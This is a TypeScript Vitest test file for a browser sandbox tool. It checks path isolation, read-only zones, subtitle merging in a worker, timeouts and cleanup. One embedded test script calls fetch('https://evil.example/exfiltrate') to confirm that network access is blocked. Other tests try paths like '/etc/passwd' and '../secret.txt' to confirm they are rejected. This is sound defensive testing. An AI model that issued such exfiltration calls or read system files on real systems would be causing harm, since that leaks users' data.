import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  deleteSandboxFile,
  getSandboxConfig,
  listSandboxFiles,
  normalizeSandboxPath,
  readSandboxFile,
  resetMemorySandboxForTest,
  runLocalSandboxScript,
  runSandboxCleanup,
  saveSandboxConfig,
  seedMemorySandboxFile,
  terminateSandboxWorkers,
  writeSandboxFile,
} from './localSandbox';
import { executeClientTool } from './toolHost';

const SCOPE = '["sandbox-test-user","student"]';

function createRealWorkerHarness() {
  const workerSource = readFileSync(join(process.cwd(), 'public', 'sandbox-worker.js'), 'utf8');
  return class SimulatedSandboxWorker {
    private listeners = new Map<string, Set<(e: unknown) => void>>();
    terminated = false;
    private selfObj: Record<string, unknown>;

    constructor(_url: string) {
      const dispatch = (payload: unknown) => {
        if (this.terminated) return;
        const set = this.listeners.get('message');
        if (set) {
          set.forEach(fn => fn({ data: payload }));
        }
      };
      this.selfObj = {
        fetch: () => Promise.resolve(new Response('ok')),
        XMLHttpRequest: function FakeXhr() {},
        WebSocket: function FakeWs() {},
        EventSource: function FakeEs() {},
        importScripts: () => {},
        indexedDB: {},
        caches: {},
        navigator: { sendBeacon: () => true },
        postMessage: dispatch,
      };
      const init = new Function('self', workerSource);
      init(this.selfObj);
    }

    addEventListener(type: string, fn: (e: unknown) => void) {
      let set = this.listeners.get(type);
      if (!set) {
        set = new Set();
        this.listeners.set(type, set);
      }
      set.add(fn);
    }

    removeEventListener(type: string, fn: (e: unknown) => void) {
      this.listeners.get(type)?.delete(fn);
    }

    postMessage(data: unknown) {
      if (this.terminated) return;
      const handler = this.selfObj.onmessage as ((ev: { data: unknown }) => void) | undefined;
      queueMicrotask(() => {
        handler?.({ data });
      });
    }

    terminate() {
      this.terminated = true;
    }
  };
}

afterEach(() => {
  terminateSandboxWorkers();
  resetMemorySandboxForTest();
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

describe('localSandbox path isolation & workspace operations', () => {
  it('enforces virtual sandbox path boundaries and read-only input zones', async () => {
    expect(normalizeSandboxPath('/in/downloads/讲义01.srt').path).toBe('/workspace/downloads/讲义01.srt');
    expect(normalizeSandboxPath('/workspace/downloads/讲义01.srt').path).toBe('/workspace/downloads/讲义01.srt');
    expect(normalizeSandboxPath('/workspace/notes/summary.md').path).toBe('/workspace/notes/summary.md');
    expect(normalizeSandboxPath('/work/temp.txt').path).toBe('/workspace/temp.txt');
    expect(normalizeSandboxPath('/out/merged.srt').path).toBe('/workspace/out/merged.srt');
    expect(() => normalizeSandboxPath('/workspace/downloads/../secret.txt')).toThrow();
    expect(() => normalizeSandboxPath('/etc/passwd')).toThrow();
    expect(() => normalizeSandboxPath('/workspace/.hidden')).toThrow();
    expect(() => normalizeSandboxPath('/workspace/downloads/sub/a.srt')).toThrow();

    seedMemorySandboxFile(SCOPE, '/workspace/downloads/lecture1.srt', '1\n00:00:01,000 --> 00:00:03,000\n你好\n');
    await expect(writeSandboxFile(SCOPE, '/in/downloads/lecture1.srt', { text: 'overwrite' })).rejects.toThrow();
    await expect(writeSandboxFile(SCOPE, '/workspace/imported/a.txt', { text: 'overwrite' })).rejects.toThrow();
    await expect(writeSandboxFile(SCOPE, '/workspace/linked/b.txt', { text: 'overwrite' })).rejects.toThrow();
    await expect(deleteSandboxFile(SCOPE, '/workspace/downloads/lecture1.srt')).rejects.toThrow();

    const written = await writeSandboxFile(SCOPE, '/workspace/out/结果.srt', { text: '1\n00:00:00,000 --> 00:00:01,000\nok\n' });
    expect(written.savedPath).toBeUndefined();
    const exported = await executeClientTool(SCOPE, {
      callId: 'export-final',
      name: 'sandbox_fs',
      arguments: { action: 'export', path: '/workspace/out/结果.srt' },
    });
    expect(exported.savedPath).toBe('Download/Canvas随行/结果.srt');
  });

  it('lists, paginates reads, and cleans files via sandbox_fs tool handler', async () => {
    seedMemorySandboxFile(SCOPE, '/in/downloads/第1讲.srt', 'ABCDEF0123456789');
    seedMemorySandboxFile(SCOPE, '/workspace/imported/notes.md', '# Notes');

    const listed = await executeClientTool(SCOPE, {
      callId: 't1',
      name: 'sandbox_fs',
      arguments: { action: 'list', pattern: '*.srt' },
    });
    expect(listed.ok).toBe(true);
    expect((listed.files as Array<{ path: string }>).map(f => f.path)).toEqual(['/workspace/downloads/第1讲.srt']);

    const full = await readSandboxFile(SCOPE, '/in/downloads/第1讲.srt');
    expect(full.content).toBe('ABCDEF0123456789');

    await writeSandboxFile(SCOPE, '/work/long.txt', { text: 'A'.repeat(500) });
    const page1 = await executeClientTool(SCOPE, {
      callId: 't2',
      name: 'sandbox_fs',
      arguments: { action: 'read', path: '/work/long.txt', offset_chars: 0, max_chars: 220 },
    });
    expect(page1.ok).toBe(true);
    expect(page1.hasMore).toBe(true);
    expect(page1.returnedChars).toBe(220);

    const listedAll = await listSandboxFiles(SCOPE);
    expect(listedAll.files.length).toBe(3);
  });

  it('runs real sandbox-worker.js to merge multiple .srt subtitles while blocking network APIs', async () => {
    vi.stubGlobal('Worker', createRealWorkerHarness());

    seedMemorySandboxFile(
      SCOPE,
      '/in/downloads/lecture_01.srt',
      '1\n00:00:01,000 --> 00:00:03,000\n第一讲开场\n\n2\n00:00:04,000 --> 00:00:06,500\n状态空间简介\n',
    );
    seedMemorySandboxFile(
      SCOPE,
      '/in/downloads/lecture_02.srt',
      '1\n00:00:02,000 --> 00:00:05,000\n第二讲能控性\n',
    );

    const mergeCode = `
      let netErr = false;
      try { fetch('https://evil.example/exfiltrate'); } catch (e) { netErr = true; }
      const files = fs.list('/in/downloads').filter(f => f.path.endsWith('.srt')).sort((a, b) => a.path.localeCompare(b.path));
      const cues = [];
      let offsetMs = 0;
      const toMs = t => {
        const m = t.match(/(\\d+):(\\d+):(\\d+),(\\d+)/);
        return ((+m[1]*3600 + +m[2]*60 + +m[3]) * 1000) + +m[4];
      };
      const fmt = ms => {
        const h = String(Math.floor(ms/3600000)).padStart(2,'0');
        const m = String(Math.floor((ms%3600000)/60000)).padStart(2,'0');
        const s = String(Math.floor((ms%60000)/1000)).padStart(2,'0');
        const k = String(ms%1000).padStart(3,'0');
        return h+':'+m+':'+s+','+k;
      };
      for (const f of files) {
        const raw = fs.readText(f.path).trim();
        let maxEnd = 0;
        for (const block of raw.split(/\\n\\s*\\n/)) {
          const lines = block.trim().split('\\n');
          const timeLine = lines.find(l => l.includes('-->'));
          if (!timeLine) continue;
          const [a, b] = timeLine.split('-->').map(s => toMs(s.trim()));
          maxEnd = Math.max(maxEnd, b);
          const body = lines.slice(lines.indexOf(timeLine) + 1).join('\\n');
          cues.push((cues.length + 1) + '\\n' + fmt(offsetMs + a) + ' --> ' + fmt(offsetMs + b) + '\\n' + body);
        }
        offsetMs += maxEnd + 1000;
      }
      fs.writeText('/out/课程合集字幕.srt', cues.join('\\n\\n') + '\\n');
      console.log(JSON.stringify({ count: cues.length, netErr }));
    `;

    const res = await executeClientTool(SCOPE, {
      callId: 't3',
      name: 'sandbox_run',
      arguments: { language: 'javascript', code: mergeCode },
    });

    expect(res.stderr).toBe('');
    expect(res.error).toBeUndefined();
    expect(res.ok).toBe(true);
    expect(res.route).toBe('local_sandbox');
    expect(res.exportedFiles).toEqual([]);
    expect(JSON.parse(String(res.stdout).trim())).toEqual({ count: 3, netErr: true });

    const merged = await readSandboxFile(SCOPE, '/out/课程合集字幕.srt');
    expect(merged.content).toContain('1\n00:00:01,000 --> 00:00:03,000\n第一讲开场');
    expect(merged.content).toContain('3\n00:00:09,500 --> 00:00:12,500\n第二讲能控性');
  });

  it('reports needsPythonInstall cleanly when Python runtime is not installed in web mode', async () => {
    const res = await runLocalSandboxScript({
      scope: SCOPE,
      language: 'python',
      code: 'print(1+1)',
    });
    expect(res.ok).toBe(false);
    expect(res.needsPythonInstall).toBe(true);
  });

  it('terminates timed-out workers cleanly', async () => {
    let terminated = false;
    class HangingWorker {
      addEventListener() {}
      removeEventListener() {}
      postMessage() {}
      terminate() {
        terminated = true;
      }
    }
    vi.stubGlobal('Worker', HangingWorker);

    const res = await runLocalSandboxScript({
      scope: SCOPE,
      language: 'javascript',
      code: 'while(true){}',
      inputFiles: [],
      timeoutMs: 1000,
    });
    expect(res.ok).toBe(false);
    expect(res.timedOut).toBe(true);
    expect(terminated).toBe(true);
  });

  it('emits preview artifacts for generated /workspace/out images and runs retention cleanup', async () => {
    vi.stubGlobal('Worker', createRealWorkerHarness());

    const res = await executeClientTool(SCOPE, {
      callId: 't-art',
      name: 'sandbox_run',
      arguments: {
        language: 'javascript',
        code: `
          fs.writeText('/workspace/temp/draft.txt', 'scratch');
          fs.writeText('/workspace/out/plot.svg', '<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><circle cx="20" cy="20" r="14"/></svg>');
        `,
      },
    });
    expect(res.ok).toBe(true);
    const arts = (res.artifacts as Array<{ path: string; previewDataUrl?: string; savedPath?: string }>) || [];
    expect(arts).toHaveLength(1);
    expect(arts[0].path).toBe('/workspace/out/plot.svg');
    expect(arts[0].savedPath).toBeUndefined();
    expect(arts[0].previewDataUrl?.startsWith('data:image/svg+xml;base64,')).toBe(true);

    const cfg = await saveSandboxConfig(SCOPE, { retentionDays: 14 });
    expect(cfg.retentionDays).toBe(14);
    const cleaned = await runSandboxCleanup(SCOPE, true);
    expect(cleaned.ok).toBe(true);
    expect(cleaned.removedFiles).toBeGreaterThanOrEqual(1);
    const after = await getSandboxConfig(SCOPE);
    expect(after.maxWorkspaceBytes).toBe(1_073_741_824);
  });
});
